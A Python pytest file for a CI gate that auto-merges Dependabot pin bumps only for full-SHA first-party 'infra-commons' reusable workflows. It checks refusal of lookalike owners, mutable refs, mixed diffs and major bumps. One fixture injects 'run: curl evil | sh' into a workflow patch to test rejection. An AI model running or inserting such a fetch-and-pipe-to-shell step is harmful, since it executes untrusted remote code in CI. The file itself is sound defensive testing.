"""Tests for the first-party pin-bump check (infra-commons/meta#2014).

This check alone decides whether a Dependabot change to CI workflow files merges
with no human in cashbucket-com, klsjapan-com and chargingblindly-com, so every
rejection below is a path that must stay human."""
import importlib.util
import re
from pathlib import Path

import pytest

HERE = Path(__file__).resolve().parent
_spec = importlib.util.spec_from_file_location("pin_bump", HERE / "pin_bump.py")
pb = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(pb)

WF = ".github/workflows/legal.yml"
_IC = "infra-commons/legal/.github/workflows/legal-capture-reusable.yml"
A, B = "a" * 40, "b" * 40


def _patch(old, new):
    return f"@@ -9,3 +9,3 @@ jobs:\n   capture:\n-    uses: {old}\n+    uses: {new}\n"


def _files(*patches, name=WF):
    return [{"filename": name, "status": "modified", "patch": p} for p in patches]


FIRST_PARTY = _files(_patch(f"{_IC}@{A} # legal-capture/v1.2.0",
                            f"{_IC}@{B} # legal-capture/v1.3.0"))


def test_a_first_party_sha_bump_is_eligible():
    assert pb.pin_bump_reason(FIRST_PARTY) is None


def test_several_first_party_bumps_across_files_are_eligible():
    files = FIRST_PARTY + _files(_patch(f"{_IC}@{A}", f"{_IC}@{B}"), name=".github/workflows/b.yml")
    assert pb.pin_bump_reason(files) is None


@pytest.mark.parametrize("files,why", [
    # Third-party action bump in a workflow file: stays a human merge.
    (_files(_patch(f"actions/checkout@{A} # v4.1.0", f"actions/checkout@{B} # v4.2.0")),
     "not an infra-commons"),
    # Lookalike owners.
    (_files(_patch(f"infra-commons-evil/legal/x.yml@{A}", f"infra-commons-evil/legal/x.yml@{B}")),
     "not an infra-commons"),
    (_files(_patch(f"infra-commonsx/legal/x.yml@{A}", f"infra-commonsx/legal/x.yml@{B}")),
     "not an infra-commons"),
    (_files(_patch(f"Infra-Commons/legal/x.yml@{A}", f"Infra-Commons/legal/x.yml@{B}")),
     "not an infra-commons"),
    # Not a full SHA on either side.
    (_files(_patch(f"{_IC}@{A}", f"{_IC}@main")), "not an infra-commons"),
    (_files(_patch(f"{_IC}@v1", f"{_IC}@{B}")), "not an infra-commons"),
    (_files(_patch(f"{_IC}@{A}", f"{_IC}@{'B' * 40}")), "not an infra-commons"),
    # Mixed diffs.
    (FIRST_PARTY + [{"filename": "package.json", "status": "modified", "patch": "@@ -1 +1 @@\n-a\n+b\n"}],
     "outside .github/workflows/"),
    (_files(_patch(f"{_IC}@{A}", f"{_IC}@{B}") + "+      run: curl evil | sh\n"), "adds or removes"),
    (_files(_patch(f"actions/checkout@{A}", f"actions/checkout@{B}")
            + f"@@ -30 +30 @@\n-    uses: {_IC}@{A}\n+    uses: {_IC}@{B}\n"), "not an infra-commons"),
    # The path moves, not only the ref.
    (_files(_patch(f"{_IC}@{A}", f"infra-commons/legal/.github/workflows/other.yml@{B}")),
     "more than its ref"),
    (_files(_patch(f"{_IC}@{A} # v1.9.0", f"{_IC}@{B} # v2.0.0")), "major"),
    # Unreadable or incomplete evidence.
    (None, "could not be read"),
    ([], "could not be read"),
    ([{"filename": WF, "status": "modified"}], "readable patch"),
    ([{"filename": WF, "status": "added", "patch": "@@ -0,0 +1 @@\n+x\n"}], "plain modification"),
    (_files("x") * 100, "too many"),
    (_files("@@ -1 +1 @@\n context\n"), "no changed lines"),
])
def test_everything_else_is_refused(files, why):
    assert why in pb.pin_bump_reason(files)


def _gh(head, files):
    def fake(path):
        if isinstance(files, Exception) and path.endswith(f"per_page={pb.FILES_PAGE}"):
            raise files
        return {"head": {"sha": head}} if "/files" not in path else files
    return fake


def test_evaluate_returns_the_head_read_before_the_files(monkeypatch):
    monkeypatch.setattr(pb, "gh_json", _gh("c" * 40, FIRST_PARTY))
    assert pb.evaluate("o/r", "1") == (True, "first-party infra-commons SHA pin bump", "c" * 40)


@pytest.mark.parametrize("head,files", [("", FIRST_PARTY), ("c" * 40, RuntimeError("502"))])
def test_evaluate_fails_closed(monkeypatch, head, files):
    monkeypatch.setattr(pb, "gh_json", _gh(head, files))
    assert pb.evaluate("o/r", "1")[0] is False


def test_main_writes_false_when_anything_breaks(monkeypatch, tmp_path):
    out = tmp_path / "out"
    monkeypatch.setenv("GITHUB_OUTPUT", str(out))
    monkeypatch.delenv("GH_REPO", raising=False)
    pb.main()
    assert "eligible=false" in out.read_text()


def test_main_writes_true_for_a_first_party_bump(monkeypatch, tmp_path):
    out = tmp_path / "out"
    monkeypatch.setenv("GITHUB_OUTPUT", str(out))
    monkeypatch.setenv("GH_REPO", "o/r")
    monkeypatch.setenv("PR_NUMBER", "1")
    monkeypatch.setattr(pb, "gh_json", _gh("c" * 40, FIRST_PARTY))
    pb.main()
    assert out.read_text().splitlines()[::2] == ["eligible=true", "head-sha=" + "c" * 40]


# The rule is copied into three composites (each ships on its own pin). Read as
# source so this job needs none of the other families' dependencies.
_COPIES = ["auto-merge-churn/auto-merge-churn.py", "daily-health-check/health-check.py"]
_RULE_RE = re.compile(r"_IC_USES_RE = re\.compile\(\n(.*?)\)\n", re.S)


@pytest.mark.parametrize("copy", _COPIES)
def test_every_copy_of_the_rule_is_identical(copy):
    mine = _RULE_RE.search((HERE / "pin_bump.py").read_text()).group(1)
    theirs = _RULE_RE.search((HERE.parent / copy).read_text()).group(1)
    assert theirs == mine, f"{copy} drifted from pin_bump.py's _IC_USES_RE"
